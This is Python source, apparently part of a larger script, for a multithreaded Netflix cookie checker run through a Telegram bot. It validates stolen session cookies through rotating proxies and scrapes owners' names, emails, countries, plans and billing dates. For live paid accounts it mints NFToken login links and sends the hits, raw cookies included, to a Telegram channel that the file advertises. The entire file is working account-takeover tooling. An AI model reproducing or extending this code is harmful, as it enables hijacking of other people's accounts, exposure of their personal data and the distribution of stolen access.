def parse_boolean_value(value):
    if isinstance(value, bool):
        return value
    if isinstance(value, (int, float)):
        return True if value == 1 else (False if value == 0 else None)
    if isinstance(value, dict):
        for key in ("value", "isUserOnHold", "holdStatus", "isOnHold", "pastDue", "isPastDue", "isVerified", "verified"):
            if key in value:
                parsed = parse_boolean_value(value.get(key))
                if parsed is not None:
                    return parsed
        return None
    cleaned = decode_netflix_value(value)
    if cleaned is None:
        return None
    lowered = str(cleaned).strip().lower()
    if lowered in {"true", "yes", "1", "on"}:
        return True
    if lowered in {"false", "no", "0", "off"}:
        return False
    return None

def format_boolean_label(value):
    parsed = parse_boolean_value(value)
    return "Yes" if parsed is True else ("No" if parsed is False else None)

def extract_bool_value(response_text, patterns):
    value = extract_first_match(response_text, patterns, re.IGNORECASE)
    if value is None:
        return None
    parsed = format_boolean_label(value)
    return parsed if parsed is not None else value

def extract_profile_names(response_text):
    names = []
    for pattern in (
        r'"profileName"\s*:\s*"([^"]+)"',
        r'"profileName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
    ):
        for found in re.findall(pattern, response_text, re.DOTALL):
            decoded = decode_netflix_value(found)
            if decoded and decoded not in names:
                names.append(decoded)
    return ", ".join(names) if names else None

def merge_info(primary, fallback):
    merged = dict(fallback or {})
    for key, value in (primary or {}).items():
        if value not in (None, "", [], {}):
            merged[key] = value
    return merged

def has_complete_account_info(info):
    if not info:
        return False
    return all(info.get(f) and info.get(f) != "null" for f in ("countryOfSignup", "membershipStatus", "localizedPlanName", "maxStreams", "videoQuality"))

def extract_info_from_graphql_payload(response_text):
    try:
        payload = json.loads(response_text)
    except Exception:
        return {}
    data = payload.get("data") if isinstance(payload, dict) else None
    if not isinstance(data, dict):
        return {}
    ga = data.get("growthAccount") or {}
    cp = data.get("currentProfile") or {}
    cur_plan = ((ga.get("currentPlan") or {}).get("plan") or {})
    nxt_plan = ((ga.get("nextPlan") or {}).get("plan") or {})
    nxt_bill = ga.get("nextBillingDate") or {}
    profiles = ga.get("profiles") or []
    email_val, email_ver = None, None
    for prof in ([cp] + list(profiles)):
        if isinstance(prof, dict):
            ge = prof.get("growthEmail") or {}
            ev = (ge.get("email") or {}).get("value")
            if ev:
                email_val, email_ver = ev, ge.get("isVerified")
                break
    info = {
        "accountOwnerName": decode_netflix_value(cp.get("name")),
        "email": decode_netflix_value(email_val),
        "countryOfSignup": decode_netflix_value(((ga.get("countryOfSignUp") or {}).get("code"))),
        "memberSince": decode_netflix_value(ga.get("memberSince")),
        "nextBillingDate": decode_netflix_value(nxt_bill.get("localDate") or nxt_bill.get("date")),
        "userGuid": decode_netflix_value(ga.get("ownerGuid") or cp.get("guid")),
        "membershipStatus": decode_netflix_value(ga.get("membershipStatus")),
        "localizedPlanName": decode_netflix_value(cur_plan.get("name") or nxt_plan.get("name")),
        "videoQuality": decode_netflix_value(cur_plan.get("videoQuality")),
        "emailVerified": format_boolean_label(email_ver),
    }
    return {k: v for k, v in info.items() if v not in (None, "", [], {})}

def extract_info(response_text):
    graphql_info = extract_info_from_graphql_payload(response_text)
    extracted = dict(graphql_info) if has_complete_account_info(graphql_info) else merge_info(graphql_info, {
        "accountOwnerName": extract_first_match(response_text, [r'"accountOwnerName"\s*:\s*"([^"]+)"', r'"firstName"\s*:\s*"([^"]+)"']),
        "email": extract_first_match(response_text, [r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"']),
        "countryOfSignup": extract_first_match(response_text, [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup":\s*"([^"]+)"']),
        "memberSince": extract_first_match(response_text, [r'"memberSince":\s*"([^"]+)"']),
        "nextBillingDate": extract_first_match(response_text, [r'"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"T]+)T', r'"nextBillingDate"\s*:\s*"([^"]+)"']),
        "userGuid": extract_first_match(response_text, [r'"userGuid":\s*"([^"]+)"']),
        "membershipStatus": extract_first_match(response_text, [r'"membershipStatus":\s*"([^"]+)"']),
        "maxStreams": extract_first_match(response_text, [r'maxStreams\":\{\"fieldType\":\"Numeric\",\"value\":([^,]+),', r'"maxStreams"\s*:\s*"?([^",}]+)"?']),
        "localizedPlanName": extract_first_match(response_text, [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"']),
        "planPrice": extract_first_match(response_text, [r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"displayPrice"\s*:\s*"([^"]+)"']),
        "videoQuality": extract_first_match(response_text, [r'"videoQuality"\s*:\s*"([^"]+)"', r'"quality"\s*:\s*"([^"]+)"']),
        "holdStatus": extract_bool_value(response_text, [r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)']),
        "profiles": extract_profile_names(response_text),
    })
    for k in ("paymentMethodType", "paymentMethodExists", "maskedCard", "holdStatus", "emailVerified", "phoneNumber", "countryOfSignup", "membershipStatus", "localizedPlanName"):
        extracted.setdefault(k, None)
    if extracted["holdStatus"] is None:
        ms = normalize_plan_key(extracted.get("membershipStatus"))
        if ms == "current_member":
            extracted["holdStatus"] = "No"
        elif any(tok in ms for tok in ("hold", "past_due", "payment_retry", "paused", "suspend")):
            extracted["holdStatus"] = "Yes"
    extracted["phoneDisplay"] = normalize_phone_number(extracted.get("phoneNumber"), extracted.get("countryOfSignup"))
    profiles = extracted.get("profiles")
    extracted["profileCount"] = len([n for n in profiles.split(", ") if n]) if profiles else None
    extracted["profilesDisplay"] = profiles
    return extracted

def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    simplified = "".join(ch for ch in unicodedata.normalize("NFKD", plan_name) if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", simplified.lower(), flags=re.UNICODE).strip("_") or "unknown"

def _int_or_none(value):
    cleaned = decode_netflix_value(value)
    if cleaned is None:
        return None
    m = re.search(r"\d+", str(cleaned))
    return int(m.group(0)) if m else None

def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value(info.get("localizedPlanName"))
    raw_quality = decode_netflix_value(info.get("videoQuality"))
    streams = _int_or_none(info.get("maxStreams"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    normalized = normalize_plan_key(raw_plan) if raw_plan else ""
    aliases = {
        "premium": {"premium", "premium_extra_member", "extra_member_premium", "premium_plan"},
        "standard_with_ads": {"standard_with_ads", "standardwithads", "estandar_con_anuncios", "padrao_com_anuncios", "standard_with_adverts"},
        "standard": {"standard", "estandar", "padrao", "standart", "standaard"},
        "basic": {"basic", "basic_with_ads", "basico", "basique"},
        "mobile": {"mobile", "ponsel", "seluler", "movil"},
    }
    for canonical, vals in aliases.items():
        if normalized in vals:
            return canonical, get_canonical_output_label(canonical)
    if streams is not None:
        q = normalize_plan_key(raw_quality) if raw_quality else ""
        if streams >= 4 or q in {"uhd", "ultra_hd", "4k"}:
            return "premium", "Premium"
        if streams >= 2 or q in {"hd", "full_hd"}:
            return "standard", "Standard"
        if streams == 1:
            return ("mobile", "Mobile") if normalized in {"ponsel", "mobile"} else ("basic", "Basic")
    return (normalize_plan_key(raw_plan), raw_plan) if raw_plan else ("unknown", "Unknown")

def is_extra_member_account(info):
    if not isinstance(info, dict):
        return False
    combined = f"{info.get('localizedPlanName') or ''} {info.get('membershipStatus') or ''}".lower()
    return any(tok in combined for tok in ("extra member", "extra_member", "miembro extra", "assinante extra"))

def is_subscribed_account(info):
    status = normalize_plan_key((info or {}).get("membershipStatus"))
    return status == "current_member" or is_extra_member_account(info)

def is_on_hold_account(info):
    hold_value = format_boolean_label((info or {}).get("holdStatus"))
    if hold_value is not None:
        return hold_value == "Yes"
    ms = normalize_plan_key((info or {}).get("membershipStatus"))
    return any(tok in ms for tok in ("hold", "past_due", "payment_retry", "paused", "suspend"))

def derive_output_plan_bucket(info, is_subscribed):
    plan_key, plan_name = derive_plan_info(info, is_subscribed)
    folder_label = get_canonical_output_label(plan_key)
    return plan_key, folder_label, plan_name or folder_label

# ----------------------------------------------------------------------
# NFToken creation + automatic expiry refresh cache
# ----------------------------------------------------------------------
_nftoken_cache = {}
_nftoken_cache_lock = threading.Lock()

def get_nftoken_expiry_utc(expires=None):
    normalized = decode_netflix_value(expires)
    if isinstance(normalized, str) and normalized.strip().isdigit():
        normalized = int(normalized.strip())
    if isinstance(normalized, (int, float)):
        try:
            ts = int(normalized)
            if len(str(abs(ts))) == 13:
                ts //= 1000
            return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        except Exception:
            pass
    return (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")

def get_nftoken_expiry_unix(expires_at_utc):
    cleaned = decode_netflix_value(expires_at_utc)
    if not cleaned:
        return None
    try:
        return int(datetime.strptime(cleaned, "%Y-%m-%d %H:%M:%S UTC").replace(tzinfo=timezone.utc).timestamp())
    except Exception:
        return None

def has_usable_nftoken(nftoken_data):
    if not isinstance(nftoken_data, dict):
        return False
    token = decode_netflix_value(nftoken_data.get("token"))
    return bool(token and str(token).strip().lower() not in {"unavailable", "unknown", "none", "null", "false"})

def is_nftoken_expiring_or_expired(nftoken_data, margin_seconds=NFTOKEN_REFRESH_MARGIN_SECONDS):
    if not has_usable_nftoken(nftoken_data):
        return True
    exp_unix = get_nftoken_expiry_unix(nftoken_data.get("expires_at_utc"))
    if exp_unix is None:
        return True
    return time.time() >= (exp_unix - margin_seconds)

def create_nftoken(cookie_dict, attempts=1, force_refresh=False):
    netflix_id = decode_netflix_value(cookie_dict.get("NetflixId"))
    if not netflix_id:
        return None, "Missing required cookies for NFToken"
    if not force_refresh:
        with _nftoken_cache_lock:
            cached = _nftoken_cache.get(netflix_id)
            if cached and not is_nftoken_expiring_or_expired(cached):
                return dict(cached), None
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    attempts = max(1, int(attempts or 1))
    last_error = "NFToken API error"
    for _ in range(attempts):
        try:
            response = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False)
            if response.status_code != 200:
                last_error = str(response.status_code) if response.status_code in (403, 429) else "NFToken API error"
                continue
            token_data = ((((response.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
            token = decode_netflix_value(token_data.get("token"))
            if token:
                payload = {"token": token, "expires_at_utc": get_nftoken_expiry_utc(token_data.get("expires"))}
                with _nftoken_cache_lock:
                    _nftoken_cache[netflix_id] = dict(payload)
                return payload, None
            last_error = "Token missing in response"
        except requests.exceptions.Timeout:
            last_error = "timeout"
        except requests.exceptions.ProxyError:
            last_error = "proxy error"
        except Exception:
            last_error = "NFToken API error"
    return None, last_error

def refresh_nftoken_if_expired(cookie_dict, nftoken_data=None, attempts=2):
    if nftoken_data and not is_nftoken_expiring_or_expired(nftoken_data):
        return nftoken_data, False
    refreshed, _ = create_nftoken(cookie_dict, attempts=max(2, attempts), force_refresh=True)
    if has_usable_nftoken(refreshed):
        return refreshed, True
    return nftoken_data, False

def get_nftoken_mode(config):
    raw_value = config.get("nftoken", False)
    if isinstance(raw_value, bool):
        return "both" if raw_value else "false"
    raw_mode = str(raw_value).strip().lower()
    if raw_mode in {"false", "off", "none", "disabled", "disable", "0"}:
        return "false"
    if raw_mode in {"pc", "desktop", "computer"}:
        return "pc"
    if raw_mode in {"mobile", "phone"}:
        return "mobile"
    return "both"

def get_add_emojis_mode(config):
    raw_value = (config or {}).get("add_emojis", "webhook")
    if isinstance(raw_value, bool):
        return "both" if raw_value else "false"
    raw_mode = str(raw_value).strip().lower()
    if raw_mode in {"false", "off", "none", "disabled", "0", "no"}:
        return "false"
    if raw_mode in {"txt", "file", "output"}:
        return "txt"
    if raw_mode in {"both", "all", "true", "on", "1"}:
        return "both"
    return "webhook"

def build_nftoken_links(token, mode):
    normalized_token = decode_netflix_value(token)
    if not normalized_token or (mode or "false").lower() == "false":
        return []
    if mode == "pc":
        return [("PC Login", f"https://netflix.com/?nftoken={normalized_token}")]
    if mode == "mobile":
        return [("Phone Login", f"https://netflix.com/unsupported?nftoken={normalized_token}")]
    return [
        ("Phone Login", f"https://netflix.com/unsupported?nftoken={normalized_token}"),
        ("PC Login", f"https://netflix.com/login?nftoken={normalized_token}"),
        ("TV Login", f"https://netflix.com/tv8?nftoken={normalized_token}"),
    ]

def normalize_output_value(value, unknown_fallback="UNKNOWN", na_when_false=False):
    cleaned = decode_netflix_value(value)
    if cleaned is None or cleaned == "":
        return unknown_fallback
    if str(cleaned).strip().lower() in {"false", "none", "null"}:
        return "N/A" if na_when_false else unknown_fallback
    return cleaned

def normalize_phone_number(value, country_code=None):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return None
    digits = re.sub(r"\D+", "", str(cleaned))
    if (decode_netflix_value(country_code) or "").strip().upper() == "IN" and digits.startswith("0") and len(digits) >= 10:
        return f"+91{digits.lstrip('0')}"
    return cleaned

def country_code_to_flag(country_code):
    raw = (decode_netflix_value(country_code) or "").strip().upper()
    if len(raw) == 2 and raw.isalpha():
        return "".join(chr(127397 + ord(ch)) for ch in raw)
    return ""

def format_country_with_flag(country_value, unknown_fallback="UNKNOWN"):
    norm = normalize_output_value(country_value, unknown_fallback=unknown_fallback)
    flag = country_code_to_flag(norm)
    return f"{norm} {flag}" if flag else norm

def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f"):
        try:
            return datetime.strptime(cleaned, fmt)
        except Exception:
            continue
    return None

def format_display_date(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %d, %Y").replace(" 0", " ") if parsed else cleaned

def format_member_since(value):
    cleaned = decode_netflix_value(value)
    if not cleaned:
        return "UNKNOWN"
    parsed = parse_localized_date(cleaned)
    return parsed.strftime("%B %Y") if parsed else cleaned

def format_cookie_file(info, cookie_content, config, is_subscribed, nftoken_data=None):
    nftoken_mode = get_nftoken_mode(config)
    divider = "-" * 98
    _, plan_label = derive_plan_info(info, is_subscribed)
    lines = [
        "Telegram: https://t.me/boulizcloudd",
        f"Name: {normalize_output_value(info.get('accountOwnerName'))}",
        f"Email: {normalize_output_value(info.get('email'))}",
        f"Country: {normalize_output_value(info.get('countryOfSignup'))}",
        f"Plan: {plan_label}",
        f"Quality: {normalize_output_value(info.get('videoQuality'))}",
        f"Next Billing: {format_display_date(info.get('nextBillingDate'))}",
    ]
    if is_subscribed and nftoken_mode != "false" and has_usable_nftoken(nftoken_data):
        lines.extend(["", divider, "", f"NFToken: {nftoken_data['token']}"])
        for label, link in build_nftoken_links(nftoken_data["token"], nftoken_mode):
            lines.append(f"{label}: {link}")
        if nftoken_data.get("expires_at_utc"):
            lines.append(f"Valid Till (UTC): {nftoken_data['expires_at_utc']}")
    lines.extend(["", divider, "", cookie_content.strip(), ""])
    return "\n".join(lines)

def build_telegram_inline_keyboard(nftoken_data, nftoken_mode):
    if not has_usable_nftoken(nftoken_data):
        return None
    token = nftoken_data["token"]
    if nftoken_mode == "pc":
        buttons = [[{"text": "PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"}]]
    elif nftoken_mode == "mobile":
        buttons = [[{"text": "Phone Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"}]]
    else:
        buttons = [
            [
                {"text": "Phone Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"},
                {"text": "PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"},
            ],
            [{"text": "TV Login", "url": f"https://www.netflix.com/tv8?nftoken={token}"}],
        ]
    return {"inline_keyboard": buttons}

def build_telegram_full_message(config, info, is_subscribed, output_filename, nftoken_data=None, use_emojis=True):
    _, plan_label = derive_plan_info(info, is_subscribed)
    country_display = format_country_with_flag(info.get("countryOfSignup"))
    lines = [
        f"<b>{html.escape(plan_label.upper())} HIT</b>",
        f"<b>Email:</b> <code>{html.escape(normalize_output_value(info.get('email')))}</code>",
        f"<b>Country:</b> {html.escape(country_display)}",
        f"<b>Plan:</b> <code>{html.escape(plan_label)}</code>",
        f"<b>Expiry:</b> {html.escape(format_display_date(info.get('nextBillingDate')))}",
        f"<b>File:</b> <code>{html.escape(output_filename)}</code>",
    ]
    keyboard = build_telegram_inline_keyboard(nftoken_data, get_nftoken_mode(config)) if has_usable_nftoken(nftoken_data) else None
    return "\n".join(lines), keyboard

def _post_telegram(bot_token, method, payload=None, files=None, data=None, timeout=20):
    if not bot_token:
        return None
    url = f"https://api.telegram.org/bot{bot_token}/{method}"
    try:
        if files is not None:
            r = requests.post(url, data=data or {}, files=files, timeout=timeout)
        else:
            r = requests.post(url, json=payload or {}, timeout=timeout)
        res = r.json() if r.ok else None
        # If Telegram rejects message_effect_id (e.g. group chat or unsupported ID), retry without it
        if isinstance(res, dict) and not res.get("ok") and "effect" in str(res.get("description", "")).lower():
            if payload and "message_effect_id" in payload:
                clean = dict(payload)
                clean.pop("message_effect_id", None)
                r = requests.post(url, json=clean, timeout=timeout)
                return r.json() if r.ok else None
            if data and "message_effect_id" in data:
                clean_data = dict(data)
                clean_data.pop("message_effect_id", None)
                r = requests.post(url, data=clean_data, files=files, timeout=timeout)
                return r.json() if r.ok else None
        return res
    except Exception:
        return None

def send_telegram(bot_token, chat_id, message_text, file_name=None, file_content=None, reply_markup=None, message_effect_id=None):
    if not bot_token or not chat_id:
        return None
    effect = (message_effect_id or "").strip()
    if file_name and file_content is not None:
        data = {"chat_id": str(chat_id), "caption": message_text, "parse_mode": "HTML"}
        if reply_markup:
            data["reply_markup"] = json.dumps(reply_markup)
        if effect:
            data["message_effect_id"] = effect
        return _post_telegram(
            bot_token,
            "sendDocument",
            files={"document": (file_name, file_content.encode("utf-8"), "text/plain")},
            data=data,
        )
    payload = {
        "chat_id": str(chat_id),
        "text": message_text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = json.dumps(reply_markup)
    if effect:
        payload["message_effect_id"] = effect
    return _post_telegram(bot_token, "sendMessage", payload=payload)

def edit_telegram_message(bot_token, chat_id, message_id, text, reply_markup=None):
    if not bot_token or not chat_id or not message_id:
        return None
    payload = {
        "chat_id": str(chat_id),
        "message_id": int(message_id),
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = json.dumps(reply_markup)
    return _post_telegram(bot_token, "editMessageText", payload=payload, timeout=15)

def send_notifications(config, info, is_subscribed, output_filename, formatted_cookie, raw_cookie_content, nftoken_data=None, message_effect_id=None):
    if not is_subscribed or is_on_hold_account(info):
        return
    tg = (config.get("notifications") or {}).get("telegram") or {}
    if not tg.get("enabled"):
        return
    plan_key, _ = derive_plan_info(info, is_subscribed)
    if not is_plan_allowed_for_notifications(tg, plan_key):
        return
    msg, keyboard = build_telegram_full_message(config, info, is_subscribed, output_filename, nftoken_data)
    mode = str(tg.get("mode", "full")).lower()
    if mode == "cookie":
        send_telegram(tg.get("bot_token", ""), tg.get("chat_id", ""), msg, output_filename, raw_cookie_content, message_effect_id=message_effect_id)
    elif mode == "nftoken":
        send_telegram(tg.get("bot_token", ""), tg.get("chat_id", ""), msg, reply_markup=keyboard, message_effect_id=message_effect_id)
    else:
        send_telegram(tg.get("bot_token", ""), tg.get("chat_id", ""), msg, output_filename, formatted_cookie, reply_markup=keyboard, message_effect_id=message_effect_id)

# ----------------------------------------------------------------------
# ZIP extraction & VPS folder structure ingestion
# ----------------------------------------------------------------------
def extract_zip_into_vps(zip_path, dest_root=None):
    target_root = dest_root or os.path.join(EXTRACTED_ROOT, datetime.now().strftime("%Y%m%d_%H%M%S"))
    os.makedirs(target_root, exist_ok=True)
    extracted_files = []
    real_root = os.path.realpath(target_root)
    with zipfile.ZipFile(zip_path, "r") as zf:
        for member in zf.infolist():
            if member.is_dir():
                continue
            member_name = member.filename.replace("\\", "/")
            if member_name.startswith("/") or ".." in member_name.split("/"):
                continue
            out_path = os.path.realpath(os.path.join(real_root, member_name))
            if not out_path.startswith(real_root + os.sep):
                continue
            os.makedirs(os.path.dirname(out_path), exist_ok=True)
            with zf.open(member, "r") as src, open(out_path, "wb") as dst:
                shutil.copyfileobj(src, dst)
            if out_path.lower().endswith((".txt", ".json")):
                extracted_files.append(out_path)
    return target_root, extracted_files

def get_cookie_tasks_from_source(source_path, country_filter="ALL"):
    tasks = []
    country_norm = (country_filter or "ALL").strip().upper()

    def _add_file(path, fname):
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
        except Exception:
            tasks.append({"kind": "read_error", "cookie_file": fname, "cookie_path": path})
            return
        bundles = extract_netflix_cookie_bundles(content)
        if not bundles:
            tasks.append({"kind": "missing_cookies", "cookie_file": fname, "cookie_path": path})
            return
        total = len(bundles)
        for b in bundles:
            tasks.append({
                "kind": "bundle",
                "cookie_file": fname,
                "cookie_path": path,
                "bundle": b,
                "bundle_index": b.get("index", 1),
                "bundle_total": total,
                "bundle_file": build_bundle_filename(fname, b.get("index", 1), total),
                "bundle_label": build_bundle_display_name(fname, b.get("index", 1), total),
                "remove_source_during_result": total <= 1,
                "country_filter": country_norm,
            })

    if os.path.isfile(source_path):
        if source_path.lower().endswith(".zip"):
            _, extracted = extract_zip_into_vps(source_path)
            for p in extracted:
                _add_file(p, os.path.basename(p))
        else:
            _add_file(source_path, os.path.basename(source_path))
    elif os.path.isdir(source_path):
        for root, _, files in os.walk(source_path):
            for fname in sorted(files):
                p = os.path.join(root, fname)
                if fname.lower().endswith(".zip"):
                    _, extracted = extract_zip_into_vps(p)
                    for ep in extracted:
                        _add_file(ep, os.path.basename(ep))
                elif fname.lower().endswith((".txt", ".json")):
                    _add_file(p, fname)
    return tasks

def get_account_page(session, proxy=None, request_timeout=15, fallback_account_page=False):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Encoding": "identity",
    }
    r = session.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=request_timeout)
    if r.status_code == 200 and r.text:
        primary = extract_info(r.text)
        if not fallback_account_page or has_complete_account_info(primary):
            return r.text, r.status_code, primary
        try:
            fb = session.get("https://www.netflix.com/YourAccount", headers=headers, proxies=proxy, timeout=request_timeout)
            fb_info = extract_info(fb.text) if (fb.status_code == 200 and fb.text) else None
        except Exception:
            fb_info = None
        return r.text, r.status_code, merge_info(primary, fb_info)
    return r.text, r.status_code, None

# ----------------------------------------------------------------------
# Hit File Loader (fixes missing hit files in Telegram UI)
# ----------------------------------------------------------------------
def _candidate_hit_roots():
    roots = [os.path.join(RESULTS_ROOT, "hits")]
    if os.path.isdir(RESULTS_ROOT):
        for entry in sorted(os.listdir(RESULTS_ROOT)):
            full = os.path.join(RESULTS_ROOT, entry)
            if os.path.isdir(full) and entry != "hits":
                roots.append(full)
    return roots

def list_hit_files(plan_filter=None, country_filter="ALL"):
    files_out = []
    seen = set()
    country_norm = (country_filter or "ALL").strip().upper()
    plan_norm = (plan_filter or "").strip().lower()

    for root in _candidate_hit_roots():
        if not os.path.isdir(root):
            continue
        for current_root, _, files in os.walk(root):
            for fname in sorted(files):
                if not fname.lower().endswith(".txt"):
                    continue
                fpath = os.path.join(current_root, fname)
                real = os.path.realpath(fpath)
                if real in seen:
                    continue
                seen.add(real)
                rel = os.path.relpath(fpath, RESULTS_ROOT).replace("\\", "/")
                parts = rel.split("/")
                plan_name = parts[1] if len(parts) >= 3 and parts[0] == "hits" else (parts[0] if len(parts) >= 2 else "Hits")
                if plan_norm and plan_norm != "all" and plan_name.lower() != plan_norm:
                    continue
                if country_norm != "ALL" and not fname.upper().startswith(country_norm + "_"):
                    continue
                files_out.append({
                    "path": fpath,
                    "name": fname,
                    "rel": rel,
                    "plan": plan_name,
                    "size": os.path.getsize(fpath),
                })
    return files_out

# ----------------------------------------------------------------------
# Core Checker (ignores Free, On Hold, Dead; writes Results/hits/<Plan>)
# ----------------------------------------------------------------------
def check_cookies(cookie_source, num_threads=None, config=None, country_filter="ALL", progress_cb=None, message_effect_id=None):
    if config is None:
        config, _ = load_config()
    if num_threads is None:
        num_threads = DEFAULT_THREADS
    num_threads = max(1, min(MAX_THREADS, int(num_threads)))

    create_base_folders()
    counts = {"hits": 0, "skipped_free": 0, "skipped_on_hold": 0, "dead": 0, "errors": 0, "processed": 0}
    plan_counts = {p: 0 for p in HIT_PLAN_FOLDERS}
    proxies = load_proxies()
    retries_cfg = config.get("retries", {})
    perf_cfg = config.get("performance", {})
    max_retry_attempts = max(1, int(retries_cfg.get("error_proxy_attempts", 3)))
    nftoken_retry_attempts = max(1, int(retries_cfg.get("nftoken_attempts", 1)))
    request_timeout = max(5, int(perf_cfg.get("request_timeout_seconds", 15)))
    fallback_account_page = bool(perf_cfg.get("fallback_account_page", False))
    retryable_status = {403, 429, 500, 502, 503, 504}
    country_norm = (country_filter or "ALL").strip().upper()

    tasks = [t for t in get_cookie_tasks_from_source(cookie_source, country_norm) if t.get("kind") == "bundle"]
    total_tasks = len(tasks)
    if not tasks:
        return {"total": 0, "counts": counts, "plans": plan_counts}

    task_queue = queue.Queue()
    for t in tasks:
        task_queue.put(t)

    stats_lock = threading.Lock()
    hits_root = os.path.join(RESULTS_ROOT, "hits")
    for p in HIT_PLAN_FOLDERS:
        os.makedirs(os.path.join(hits_root, p), exist_ok=True)

    def get_next_proxy(used):
        if not proxies:
            return None, None
        avail = [i for i in range(len(proxies)) if i not in used] or list(range(len(proxies)))
        idx = random.choice(avail)
        return proxies[idx], idx

    def process_task(task):
        bundle = task["bundle"]
        netscape_content = bundle.get("netscape_text", "")
        cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape_content)
        if not cookies or not has_required_netflix_cookies(cookies):
            with stats_lock:
                counts["dead"] += 1
                counts["processed"] += 1
            return

        session = requests.Session()
        session.cookies.update(cookies)
        used_proxies = set()
        status_code, response_text, extracted_info = None, None, None
        for attempt in range(max_retry_attempts):
            proxy, p_idx = get_next_proxy(used_proxies)
            if p_idx is not None:
                used_proxies.add(p_idx)
            try:
                response_text, status_code, extracted_info = get_account_page(
                    session, proxy, request_timeout=request_timeout, fallback_account_page=fallback_account_page
                )
                if status_code == 200 and response_text:
                    break
                if status_code not in retryable_status:
                    break
            except Exception:
                if attempt == max_retry_attempts - 1:
                    with stats_lock:
                        counts["errors"] += 1
                        counts["processed"] += 1
                    return

        if status_code != 200 or not response_text:
            with stats_lock:
                counts["dead"] += 1
                counts["processed"] += 1
            return

        info = extracted_info or extract_info(response_text)
        country = (decode_netflix_value(info.get("countryOfSignup")) or "UNKNOWN").upper()
        if country_norm != "ALL" and country != country_norm:
            with stats_lock:
                counts["processed"] += 1
            return

        is_sub = is_subscribed_account(info)
        if not is_sub:
            with stats_lock:
                counts["skipped_free"] += 1
                counts["processed"] += 1
            return
        if is_on_hold_account(info):
            with stats_lock:
                counts["skipped_on_hold"] += 1
                counts["processed"] += 1
            return

        _, plan_folder, _ = derive_output_plan_bucket(info, True)
        if plan_folder not in HIT_PLAN_FOLDERS:
            plan_folder = "Standard"

        nftoken_data = None
        if get_nftoken_mode(config) != "false":
            nftoken_data, _ = create_nftoken(cookies, attempts=max(2, nftoken_retry_attempts))
            nftoken_data, _ = refresh_nftoken_if_expired(cookies, nftoken_data, attempts=2)

        safe_country = re.sub(r'[<>:"/\\|?*]+', "_", country).strip() or "UNKNOWN"
        safe_email = re.sub(r'[<>:"/\\|?*]+', "_", decode_netflix_value(info.get("email")) or f"user_{random.randint(1000,9999)}")
        filename = f"{safe_country}_{safe_email}.txt"
        out_path = os.path.join(hits_root, plan_folder, filename)
        formatted = format_cookie_file(info, netscape_content, config, True, nftoken_data)
        write_text_file_safely(out_path, formatted)

        with stats_lock:
            counts["hits"] += 1
            counts["processed"] += 1
            plan_counts[plan_folder] = plan_counts.get(plan_folder, 0) + 1

        send_notifications(config, info, True, filename, formatted, netscape_content, nftoken_data, message_effect_id=message_effect_id)

    def worker():
        while True:
            try:
                t = task_queue.get_nowait()
            except queue.Empty:
                break
            process_task(t)

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(num_threads)]
    for t in threads:
        t.start()

    frame_idx = 0
    while any(t.is_alive() for t in threads):
        for t in threads:
            t.join(timeout=0.6)
        frame_idx = (frame_idx + 1) % len(SPINNER_FRAMES)
        if progress_cb:
            with stats_lock:
                snap_counts = dict(counts)
                snap_plans = dict(plan_counts)
            progress_cb(SPINNER_FRAMES[frame_idx], snap_counts, snap_plans, total_tasks)

    return {"total": total_tasks, "counts": counts, "plans": plan_counts}

# ----------------------------------------------------------------------
# Telegram UI Handler + Automatic Bot Commands Setup
# ----------------------------------------------------------------------
BOT_COMMANDS = [
    {"command": "start", "description": "Open checker UI & menu"},
    {"command": "hits", "description": "Browse & load saved hit files"},
    {"command": "effects", "description": "Set button message effect"},
    {"command": "check", "description": "Check VPS hits folder (or .zip)"},
    {"command": "country", "description": "Set country filter (ALL, IN, US)"},
    {"command": "threads", "description": "Set thread count (default 40)"},
    {"command": "refresh", "description": "Refresh expired NFToken links"},
    {"command": "status", "description": "Show VPS folders & hit counts"},
]

def setup_bot_commands(bot_token):
    if not bot_token:
        return
    _post_telegram(bot_token, "setMyCommands", payload={"commands": BOT_COMMANDS}, timeout=15)

def _main_menu_keyboard(state):
    eff_key = state.get("effect_key", "fire")
    eff_label = MESSAGE_EFFECT_PRESETS.get(eff_key, ("🔥 Fire", ""))[0]
